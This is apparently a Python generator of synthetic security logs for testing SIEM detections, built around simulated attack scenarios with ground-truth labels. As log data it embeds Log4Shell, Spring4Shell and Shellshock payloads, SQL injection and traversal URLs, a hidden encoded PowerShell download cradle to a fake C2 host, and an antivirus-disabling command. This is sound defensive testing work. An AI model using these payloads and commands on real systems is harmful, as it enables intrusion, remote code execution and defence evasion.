"""
Simulateur de sources de sécurité : produit des logs BRUTS, au format des éditeurs.

Le parsing est volontairement laissé à l'Eventhouse (update policy), comme avec de
vraies sources. Chaque événement malveillant porte une vérité terrain (Labels) qui
sert uniquement à mesurer la qualité des détections, jamais à détecter.

Sources : linux_sshd, nginx_access, windows_security, paloalto, entra_id, ai_gateway
Incidents de collecte simulés : source muette, changement de format, retard, doublons, horloge fausse.
Bibliothèque standard uniquement : le fichier tourne tel quel dans un notebook Fabric.
"""

from __future__ import annotations

import base64
import csv
import hashlib
import json
import functools
import random
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

# Blocs d'adresses publics utilisés pour la géolocalisation (données simulées).
ATTACK_NETS = ["5.188.206", "45.155.205", "185.220.101", "91.240.118", "218.92.0",
               "222.186.42", "175.45.176", "103.99.0", "194.165.16", "80.94.95"]
LEGIT_USERS = ["asmaa.benali", "marc.dubois", "sophie.martin", "alex.chen",
               "priya.sharma", "carlos.silva", "elena.kovac", "yuki.tanaka"]
# Chaque utilisateur se connecte toujours depuis le même réseau « habituel ».
HOME_IP = {u: f"{net}.{20 + i}" for i, (u, net) in enumerate(zip(LEGIT_USERS, [
    "105.158.10", "81.192.52", "90.84.161", "212.217.8", "105.66.3", "81.249.20", "105.158.77", "90.63.12"]))}
WEB_CLIENTS = [f"105.158.{i}.{10 + i}" for i in range(1, 30)] + [f"81.192.{i}.{40 + i}" for i in range(1, 20)]
LINUX_HOSTS = ["web-prod-01", "web-prod-02", "db-prod-01", "bastion-01", "k8s-worker-01"]
WIN_HOSTS = ["ws-finance-07", "ws-hr-03", "ws-dev-12", "ws-sales-21", "srv-ad-01", "srv-file-02"]
HOST_IP = {h: f"10.0.{10 + i}.{20 + i}" for i, h in enumerate(WIN_HOSTS)}
SCANNER_UAS = ["sqlmap/1.7.2#stable (https://sqlmap.org)", "Mozilla/5.0 (Nikto/2.5.0)",
               "masscan/1.3.2", "Mozilla/5.0 (compatible; Nuclei - Open-source project)"]
LEGIT_UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0.0.0 Safari/537.36",
             "Mozilla/5.0 (X11; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0"]
LEGIT_PATHS = ["/", "/index.html", "/products", "/api/v1/orders", "/static/js/app.js", "/login",
               "/docs/jndi-naming-guide", "/blog/spring-class-module-guide", "/blog/shellshock-lessons-learned"]
SAAS = [("52.96.10.20", "ms-office365"), ("20.190.159.4", "ms-update"),
        ("142.250.74.110", "google-base"), ("151.101.1.69", "web-browsing"), ("104.16.132.229", "ssl")]
CLOUD_APPS = ["Microsoft Teams", "Office 365 Exchange Online", "SharePoint Online", "Azure Portal"]
AI_AGENTS = {"assistant-rh": ["search_policies", "get_leave_balance"], "copilote-support": ["search_tickets", "search_kb"],
             "agent-achats": ["search_suppliers", "get_invoice"]}
WORKSTATIONS = [f"10.0.{20 + i // 10}.{30 + 7 * i}" for i in range(30)]
CVE_PROBES = {
    "CVE-2021-44228": [("url", "/?x=${jndi:ldap://203.0.113.9:1389/a}"),
                       ("url", "/%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%2Fa%7D"),
                       ("ua", "${${lower:j}ndi:${lower:l}dap://203.0.113.9/a}"),
                       ("ua", "${${::-j}${::-n}${::-d}${::-i}:${::-l}dap://203.0.113.9/a}")],
    "CVE-2022-22965": [("url", "/app/index?class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp"),
                       ("url", "/app/login?class%2Emodule%2EclassLoader.resources.context.parent=1")],
    "CVE-2014-6271": [("ua", "() { :;}; echo shellshock-scan"),
                      ("ua", "() { ignored; }; /bin/bash -c 'id'")],
}


def scenario(method):
    """Tirage propre à chaque attaque : même graine = même attaquant, mêmes volumes, quelle que soit l'heure du chargement.
    Sans cela, le bruit de fond (qui dépend de l'heure) décale les tirages et change l'histoire à chaque rechargement."""
    @functools.wraps(method)
    def run(self, *args, **kwargs):
        if self.seed is None:
            return method(self, *args, **kwargs)
        n = self.runs[method.__name__] = self.runs.get(method.__name__, 0) + 1
        shared, self.r = self.r, random.Random(f"{self.seed}|{method.__name__}|{n}")
        try:
            return method(self, *args, **kwargs)
        finally:
            self.r = shared
    return run


class Generator:
    def __init__(self, seed: int | None = None):
        self.seed, self.runs = seed, {}
        self.r = random.Random(seed)
        self.events: list[dict] = []
        self.attackers: dict[str, str] = {}   # ip -> scénario (alimente le flux CTI simulé)
        # incidents de collecte : [(source ou "*", début, fin, effet)], effet = "silent" | "format" | "lag"
        self.incidents: list[tuple[str, datetime, datetime, str]] = []
        self.duplicate_rate = 0.0             # part des événements livrés deux fois (« au moins une fois »)

    # ------------------------------------------------------------------ primitives
    def _ip(self) -> str:
        return f"{self.r.choice(ATTACK_NETS)}.{self.r.randint(2, 250)}"

    def _attacker(self, scenario: str) -> str:
        ip = self._ip()
        self.attackers[ip] = scenario
        return ip

    def _aid(self, prefix: str) -> str:
        return f"{prefix}-{uuid.UUID(int=self.r.getrandbits(128)).hex[:8]}"

    def _emit(self, ts: datetime, source: str, raw: str, labels: dict | None = None, collected: datetime | None = None) -> None:
        lag = self.r.uniform(0.5, 6)
        for src, start, end, effect in self.incidents:
            if src in (source, "*") and start <= ts < end:
                if effect == "silent":
                    return                                   # agent arrêté : rien n'est envoyé
                if effect == "format":
                    raw += f" rt={self.r.uniform(0.01, 0.9):.3f}"   # nouveau log_format, non prévu par le parser
                if effect == "lag":
                    lag = self.r.uniform(120, 480)           # file d'attente saturée
        collected = collected or ts + timedelta(seconds=lag)
        row = {"CollectedAt": _iso(collected), "SourceType": source, "Raw": raw, "Labels": labels or {}, "_ts": collected}
        self.events.append(row)
        if self.duplicate_rate and self.r.random() < self.duplicate_rate:
            again = collected + timedelta(seconds=self.r.uniform(1, 20))
            self.events.append(row | {"CollectedAt": _iso(again), "_ts": again})

    # ------------------------------------------------------------------ formats bruts
    def ssh(self, ts, ip, user, ok, host=None, labels=None, invalid=False, collected=None):
        host = host or self.r.choice(LINUX_HOSTS)
        verb = "Accepted" if ok else "Failed"
        inv = "invalid user " if invalid and not ok else ""
        self._emit(ts, "linux_sshd",
                   f"{_iso(ts)} {host} sshd[{self.r.randint(1000, 99999)}]: {verb} password for {inv}{user} "
                   f"from {ip} port {self.r.randint(30000, 65000)} ssh2", labels, collected)

    def nginx(self, ts, ip, url="/", status=200, ua=None, referrer="-", labels=None):
        ua = ua or self.r.choice(LEGIT_UAS)
        self._emit(ts, "nginx_access",
                   f'{ip} - - [{_iso(ts)}] "GET {url} HTTP/1.1" {status} {self.r.randint(200, 50000)} '
                   f'"{referrer}" "{ua}"', labels)

    def win(self, ts, event_id, host, data, labels=None, clock_error=timedelta(0)):
        doc = {"TimeCreated": _iso(ts + clock_error), "EventID": event_id, "Computer": host,
               "HostIp": HOST_IP.get(host, ""), "Channel": "Security", "EventData": data}
        self._emit(ts, "windows_security", json.dumps(doc, separators=(",", ":")), labels)

    def pan(self, ts, src, dst, app, action="allow", subtype="end", sent=None, received=None,
            dport=443, labels=None, kind="TRAFFIC"):
        sent = self.r.randint(500, 400_000) if sent is None else sent
        received = self.r.randint(200, 2000) if received is None else received
        rule = "allow-web" if action == "allow" else "ips-inspection"
        self._emit(ts, "paloalto",
                   f"{_iso(ts)},{kind},{subtype},{src},{self.r.randint(49152, 65535)},{dst},{dport},{app},tcp,"
                   f"{action},{rule},{sent},{received},fw-edge-01", labels)

    def entra_signin(self, ts, user, ip, country, code="0", app=None, protocol="oAuth2", session=None, labels=None):
        """SignInLogs, au format des paramètres de diagnostic de Microsoft Entra ID."""
        doc = {"time": _iso(ts), "category": "SignInLogs", "operationName": "Sign-in activity", "resultType": code,
               "callerIpAddress": ip, "location": country,
               "properties": {"userPrincipalName": f"{user}@corp.example", "appDisplayName": app or self.r.choice(CLOUD_APPS),
                              "authenticationProtocol": protocol, "authenticationRequirement": "multiFactorAuthentication",
                              "sessionId": session or self._aid("s"), "deviceDetail": {"isCompliant": labels is None}}}
        self._emit(ts, "entra_id", json.dumps(doc, separators=(",", ":")), labels)

    def entra_consent(self, ts, user, ip, app, permissions, verified, labels=None):
        doc = {"time": _iso(ts), "category": "AuditLogs", "operationName": "Consent to application", "resultType": "Success",
               "callerIpAddress": ip, "properties": {
                   "initiatedBy": {"user": {"userPrincipalName": f"{user}@corp.example"}},
                   "targetResources": [{"displayName": app, "permissions": permissions, "publisherVerified": verified}]}}
        self._emit(ts, "entra_id", json.dumps(doc, separators=(",", ":")), labels)

    def ai(self, ts, user, ip, agent, event="prompt", tool="", guardrail="none", action="allow", sent=None, session=None, labels=None):
        """Journal d'une passerelle d'agents IA : jamais le texte du prompt, seulement son empreinte."""
        doc = {"ts": _iso(ts), "event": event, "user": user, "src_ip": ip, "agent": agent, "session": session or self._aid("ai"),
               "model": "llm-interne", "tool": tool, "guardrail": guardrail, "action": action,
               "tokens_in": self.r.randint(30, 900), "tokens_out": self.r.randint(20, 1200),
               "bytes_out": self.r.randint(2_000, 200_000) if sent is None else sent,
               "prompt_sha256": hashlib.sha256(str(self.r.random()).encode()).hexdigest()[:16]}
        self._emit(ts, "ai_gateway", json.dumps(doc, separators=(",", ":")), labels)

    # ------------------------------------------------------------------ activité normale
    def baseline(self, start: datetime, hours: float):
        n_hours = max(1, int(round(hours)))
        for h in range(n_hours):
            t0 = start + timedelta(hours=h)
            load = 1.0 if 8 <= t0.hour <= 18 else 0.4
            at = lambda: t0 + timedelta(seconds=self.r.uniform(0, 3599))
            for _ in range(int(30 * load)):
                u = self.r.choice(LEGIT_USERS)
                self.ssh(at(), HOME_IP[u], u, self.r.random() > 0.08)
            for _ in range(int(150 * load)):
                self.nginx(at(), self.r.choice(WEB_CLIENTS), self.r.choice(LEGIT_PATHS),
                           200 if self.r.random() > 0.05 else 404)
            for _ in range(int(40 * load)):
                u, host = self.r.choice(LEGIT_USERS), self.r.choice(WIN_HOSTS)
                kind = self.r.choice([4624, 4624, 4634, 4688, 4688, 4672])
                data = {"TargetUserName": u, "SubjectUserName": u}
                if kind == 4624:
                    data.update(LogonType="2", IpAddress=HOST_IP[host])
                if kind == 4688:
                    proc = self.r.choice(["outlook.exe", "chrome.exe", "teams.exe", "winword.exe"])
                    data.update(NewProcessName=proc, CommandLine=f"C:\\Program Files\\{proc}")
                self.win(at(), kind, host, data)
            for _ in range(int(60 * load)):
                dst, app = self.r.choice(SAAS)
                self.pan(at(), self.r.choice(WORKSTATIONS), dst, app)
            for _ in range(int(35 * load)):
                u = self.r.choice(LEGIT_USERS)
                draw = self.r.random()             # fautes de frappe et refus MFA isolés : normaux
                self.entra_signin(at(), u, HOME_IP[u], "FR" if HOME_IP[u].startswith(("81.", "90.")) else "MA",
                                  "50126" if draw < 0.04 else "500121" if draw < 0.05 else "0")
            if h % 5 == 0:                         # un développeur utilise légitimement le code d'appareil (CLI)
                self.entra_signin(at(), "alex.chen", HOME_IP["alex.chen"], "MA", "0", "Azure CLI", "deviceCode")
            for _ in range(int(45 * load)):
                u, agent = self.r.choice(LEGIT_USERS), self.r.choice(list(AI_AGENTS))
                if self.r.random() < 0.35:
                    self.ai(at(), u, HOME_IP[u], agent, "tool_call", self.r.choice(AI_AGENTS[agent]))
                else:
                    hit = self.r.random() < 0.01   # question maladroite bloquée par le garde-fou
                    self.ai(at(), u, HOME_IP[u], agent, "prompt", guardrail="prompt_injection" if hit else "none",
                            action="block" if hit else "allow", sent=0)
            for _ in range(2):                     # échec local : Windows écrit « - » à la place de l'adresse
                self.win(at(), 4625, self.r.choice(WIN_HOSTS), {"TargetUserName": self.r.choice(LEGIT_USERS), "LogonType": "2", "IpAddress": "-"})

    def noise_parse_errors(self, start: datetime, hours: float, n: int = 40):
        """Lignes réalistes non couvertes par les parsers : alimentent la table parse_errors."""
        for _ in range(n):
            ts = start + timedelta(seconds=self.r.uniform(0, hours * 3600))
            if self.r.random() < 0.6:
                self._emit(ts, "linux_sshd",
                           f"{_iso(ts)} bastion-01 sshd[{self.r.randint(1000, 9999)}]: "
                           f"Connection closed by {self._ip()} port 4022 [preauth]")
            else:
                self._emit(ts, "nginx_access", f"{self.r.choice(WEB_CLIENTS)} - - [{_iso(ts)}] \"GET /prod")

    # ------------------------------------------------------------------ attaques
    @scenario
    def ssh_brute_force(self, start, success=False):
        aid, ip = self._aid("bf"), self._attacker("ssh_brute_force")
        user, host = self.r.choice(["root", "admin", "ubuntu", "oracle"]), self.r.choice(LINUX_HOSTS)
        lab = _label(aid, "ssh_brute_force", "03-credential-access", "T1110")
        for i in range(60):
            self.ssh(start + timedelta(seconds=i * 8), ip, user, False, host, lab, invalid=True)
        if success:
            self.ssh(start + timedelta(seconds=500), ip, user, True, host,
                     _label(aid, "ssh_brute_force", "04-initial-access", "T1078"))

    @scenario
    def web_scan(self, start):
        aid, ip = self._aid("scan"), self._attacker("web_scan")
        for i in range(50):
            ts = start + timedelta(seconds=i * 6)
            kind = self.r.choice(["scan", "scan", "sqli", "xss", "traversal"])
            url = {"scan": self.r.choice(["/admin", "/.env", "/wp-login.php", "/.git/config"]),
                   "sqli": "/products?id=1' OR '1'='1", "xss": "/search?q=<script>alert(1)</script>",
                   "traversal": "/download?file=../../../../etc/passwd"}[kind]
            self.nginx(ts, ip, url, self.r.choice([403, 404, 500]), self.r.choice(SCANNER_UAS),
                       labels=_label(aid, "web_scan", "01-reconnaissance", "T1595.002"))

    @scenario
    def cve_attempts(self, start):
        aid, ip = self._aid("cve"), self._attacker("cve_attempts")
        i = 0
        for cve, probes in CVE_PROBES.items():
            for where, payload in probes:
                ts = start + timedelta(seconds=i * 20)
                lab = _label(aid, "cve_attempts", "02-initial-access", "T1190") | {"cve": cve}
                self.nginx(ts, ip, payload if where == "url" else "/index.html", 404,
                           payload if where == "ua" else None, labels=lab)
                i += 1

    @scenario
    def kill_chain(self, start: datetime, minutes: float = 40):
        """Intrusion complète sur trois sources : un attaquant, une victime."""
        aid = self._aid("apt")
        attacker = self._attacker("kill_chain")
        c2 = self._attacker("kill_chain_c2")
        user, host = self.r.choice(["sophie.martin", "marc.dubois", "alex.chen"]), self.r.choice(WIN_HOSTS[:4])
        victim_ip = HOST_IP[host]
        at = lambda f: start + timedelta(minutes=minutes * f)
        tag = lambda stage, tech: _label(aid, "kill_chain", stage, tech)

        for i in range(25):
            self.nginx(at(0.08 * i / 25), attacker, self.r.choice(["/admin", "/.env", "/.git/config"]), 404,
                       self.r.choice(SCANNER_UAS), labels=tag("01-reconnaissance", "T1595.002"))
        for i in range(10):
            self.nginx(at(0.08 + 0.06 * i / 10), attacker, "/products?id=1 UNION SELECT username,password FROM users--",
                       500, SCANNER_UAS[0], labels=tag("02-initial-access", "T1190"))
        for i in range(40):
            self.win(at(0.15 + 0.22 * i / 40), 4625, host,
                     {"TargetUserName": self.r.choice([user, "administrator", "svc_backup", "svc_sql"]),
                      "LogonType": "10", "IpAddress": attacker}, tag("03-credential-access", "T1110"))
        self.win(at(0.40), 4624, host, {"TargetUserName": user, "LogonType": "10", "IpAddress": attacker},
                 tag("04-initial-access", "T1133"))
        cradle = f"IEX (New-Object Net.WebClient).DownloadString('https://{c2}/update.ps1')"
        enc = base64.b64encode(cradle.encode("utf-16-le")).decode()
        self.win(at(0.44), 4688, host, {"SubjectUserName": user, "NewProcessName": "powershell.exe",
                                        "CommandLine": f"powershell.exe -NoP -W Hidden -EncodedCommand {enc}"},
                 tag("05-execution", "T1059.001"))
        for j, cmd in enumerate(["cmd.exe /c whoami /priv", 'cmd.exe /c net group "Domain Admins" /domain',
                                 "cmd.exe /c nltest /dclist:corp.local"]):
            self.win(at(0.48 + 0.02 * j), 4688, host,
                     {"SubjectUserName": user, "NewProcessName": "cmd.exe", "CommandLine": cmd},
                     tag("06-discovery", "T1087"))
        self.win(at(0.58), 4648, host, {"SubjectUserName": user, "TargetUserName": "Administrator",
                                        "TargetServerName": "srv-ad-01"}, tag("07-privilege-escalation", "T1078"))
        self.win(at(0.59), 4672, host, {"SubjectUserName": "Administrator"}, tag("07-privilege-escalation", "T1078"))
        self.win(at(0.64), 4720, host, {"SubjectUserName": "Administrator", "TargetUserName": "svc_updater"},
                 tag("08-persistence", "T1136.001"))
        for k in range(24):
            self.pan(at(0.46 + 0.54 * k / 24) + timedelta(seconds=self.r.uniform(-2, 2)), victim_ip, c2, "ssl",
                     sent=self.r.randint(400, 4000), labels=tag("09-command-and-control", "T1071.001"))
        for m in range(3):
            self.pan(at(0.85 + 0.04 * m), victim_ip, c2, "ssl", sent=self.r.randint(80, 220) * 1024 * 1024,
                     labels=tag("10-exfiltration", "T1041"))

    # ------------------------------------------------------------------ attaques récentes : identité, IA, SIEM aveuglé
    @scenario
    def mfa_fatigue(self, start):
        """Mot de passe déjà volé : la victime reçoit des demandes MFA jusqu'à en accepter une, puis l'attaquant s'installe."""
        aid, ip = self._aid("mfa"), self._attacker("mfa_fatigue")
        user = "priya.sharma"
        for i in range(12):
            self.entra_signin(start + timedelta(seconds=i * 45), user, ip, "RU", "500121",
                              labels=_label(aid, "mfa_fatigue", "03-credential-access", "T1621"))
        self.entra_signin(start + timedelta(minutes=10), user, ip, "RU", "0", labels=_label(aid, "mfa_fatigue", "04-initial-access", "T1078"))
        self.entra_consent(start + timedelta(minutes=14), user, ip, "PDF Viewer Pro", "Mail.Read Files.ReadWrite.All offline_access", False,
                           _label(aid, "mfa_fatigue", "08-persistence", "T1528"))

    @scenario
    def device_code_phishing(self, start):
        """La victime saisit le code de l'attaquant : le MFA est validé pour lui. La session est ensuite rejouée ailleurs."""
        aid = self._aid("dc")
        ip, replay = "2400:3200::" + format(self.r.randint(16, 4095), "x"), self._attacker("device_code_phishing")
        self.attackers[ip] = "device_code_phishing"
        while replay.startswith(("218.92.", "222.186.")):      # rejeu depuis un autre pays que la première connexion
            replay = self._attacker("device_code_phishing")
        user, session = "carlos.silva", self._aid("s")
        self.entra_signin(start, user, ip, "CN", "0", "Microsoft Office", "deviceCode", session,
                          _label(aid, "device_code_phishing", "02-initial-access", "T1528"))
        for i in range(8):
            self.entra_signin(start + timedelta(minutes=6 + 2 * i), user, replay, "RU", "0", "SharePoint Online", "oAuth2", session,
                              _label(aid, "device_code_phishing", "08-lateral-movement", "T1550.004"))

    @scenario
    def prompt_injection(self, start):
        aid, user = self._aid("inj"), "yuki.tanaka"
        session = self._aid("ai")
        for i in range(9):
            self.ai(start + timedelta(seconds=i * 70), user, HOME_IP[user], "assistant-rh", "prompt",
                    guardrail=self.r.choice(["prompt_injection", "prompt_injection", "jailbreak"]), action="block", sent=0, session=session,
                    labels=_label(aid, "prompt_injection", "02-initial-access", "AML.T0051"))

    @scenario
    def ai_agent_exfiltration(self, start):
        """Un agent détourné appelle ses propres outils, autorisés, mais sort cent fois plus de données que d'habitude."""
        aid, user = self._aid("agt"), "elena.kovac"
        for i in range(6):
            self.ai(start + timedelta(seconds=i * 90), user, HOME_IP[user], "agent-achats", "tool_call", "get_invoice",
                    sent=self.r.randint(12, 30) * 1024 * 1024, labels=_label(aid, "ai_agent_exfiltration", "10-exfiltration", "AML.T0086"))

    @scenario
    def defense_impairment(self, start, host="srv-file-02"):
        """L'attaquant coupe l'antivirus puis efface le journal de sécurité."""
        aid = self._aid("def")
        lab = _label(aid, "defense_impairment", "07-defense-impairment", "T1685")
        self.win(start, 4688, host, {"SubjectUserName": "svc_backup", "NewProcessName": "powershell.exe",
                                     "CommandLine": "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true"}, lab)
        self.win(start + timedelta(minutes=2), 1102, host, {"SubjectUserName": "svc_backup"}, lab)

    # ------------------------------------------------------------------ cas délicats
    @scenario
    def late_brute_force(self, start, delay_min=45):
        """Force brute sur un serveur coupé du réseau : tous les logs arrivent d'un coup, bien après l'attaque."""
        aid, ip = self._aid("late"), self._attacker("ssh_brute_force_late")
        lab = _label(aid, "ssh_brute_force_late", "03-credential-access", "T1110")
        flush = start + timedelta(minutes=delay_min)
        for i in range(40):
            self.ssh(start + timedelta(seconds=i * 6), ip, "root", False, "db-prod-01", lab, invalid=True,
                     collected=flush + timedelta(seconds=i * 0.2))
        return ip

    @scenario
    def log_forging(self, start, framed="8.8.8.8"):
        """L'attaquant met une fausse adresse dans le nom d'utilisateur pour faire accuser quelqu'un d'autre."""
        aid, ip = self._aid("forge"), self._attacker("log_forging")
        lab = _label(aid, "log_forging", "03-credential-access", "T1110")
        for i in range(30):
            self.ssh(start + timedelta(seconds=i * 10), ip, f"root from {framed} port 22 ssh2", False, "bastion-01", lab, invalid=True)
        return ip

    def wrong_clock(self, start, host="ws-dev-12", hours=3):
        for i in range(8):
            u = "alex.chen"
            self.win(start + timedelta(minutes=2 * i), 4688, host, {"SubjectUserName": u, "TargetUserName": u, "NewProcessName": "chrome.exe",
                     "CommandLine": "C:\\Program Files\\chrome.exe"}, clock_error=timedelta(hours=hours))

    # ------------------------------------------------------------------ jeux complets
    def history(self, end: datetime, hours: int = 24):
        """Historique : bruit normal + attaques et incidents de collecte répartis sur la période."""
        start = end - timedelta(hours=hours)
        at = lambda f: start + timedelta(hours=hours * f)
        if hours >= 12:
            self.duplicate_rate = 0.01
            self.incidents = [("windows_security", at(0.525), at(0.525) + timedelta(minutes=60), "silent"),
                              ("nginx_access", at(0.90), at(0.90) + timedelta(minutes=90), "format"),
                              ("*", at(0.965), at(0.965) + timedelta(minutes=30), "lag")]
        self.baseline(start, hours)
        self.noise_parse_errors(start, hours)
        for f in (0.10, 0.45, 0.80):
            self.ssh_brute_force(at(f))
        self.ssh_brute_force(at(0.62), success=True)
        for f in (0.20, 0.70):
            self.web_scan(at(f))
        self.cve_attempts(at(0.35))
        for f in (0.30, 0.85):
            self.kill_chain(at(f))
        self.mfa_fatigue(at(0.15))
        self.device_code_phishing(at(0.25))
        self.prompt_injection(at(0.40))
        self.ai_agent_exfiltration(at(0.50))
        self.late_brute_force(at(0.575))
        self.log_forging(at(0.66))
        self.defense_impairment(at(0.75))
        self.wrong_clock(at(0.77))
        # un utilisateur légitime « se connecte » depuis un pays jamais vu : mot de passe volé
        self.ssh(end - timedelta(minutes=30), "175.45.176.77", "yuki.tanaka", True, "bastion-01",
                 _label(self._aid("pwd"), "stolen_password", "04-initial-access", "T1078"))
        return self

    def rows(self) -> list[dict]:
        ordered = sorted(self.events, key=lambda e: e["_ts"])
        return [{k: v for k, v in e.items() if k != "_ts"} for e in ordered]

    @scenario
    def threat_intel(self, coverage: float = 0.7, noise: int = 40) -> list[dict]:
        """Flux CTI simulé : connaît une partie des attaquants + des IP jamais vues."""
        out = [{"Indicator": ip, "Feed": "sim-c2-tracker" if s.endswith("c2") else "sim-abuse-ip",
                "Confidence": self.r.choice(["High", "Medium"])}
               for ip, s in self.attackers.items() if s.endswith("c2") or self.r.random() < coverage]
        out += [{"Indicator": self._ip(), "Feed": "sim-abuse-ip", "Confidence": "Low"} for _ in range(noise)]
        # Flux d'un partenaire : une adresse légitime dans ce fichier crée de fausses alertes (R11).
        with open(Path(__file__).with_name("cti_partenaire.csv"), encoding="utf-8") as f:
            out += list(csv.DictReader(f))
        return out


def _label(aid: str, scenario: str, stage: str, technique: str) -> dict:
    return {"ground_truth": "malicious", "attack_id": aid, "scenario": scenario,
            "stage": stage, "technique": technique}


def _iso(ts: datetime) -> str:
    return ts.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
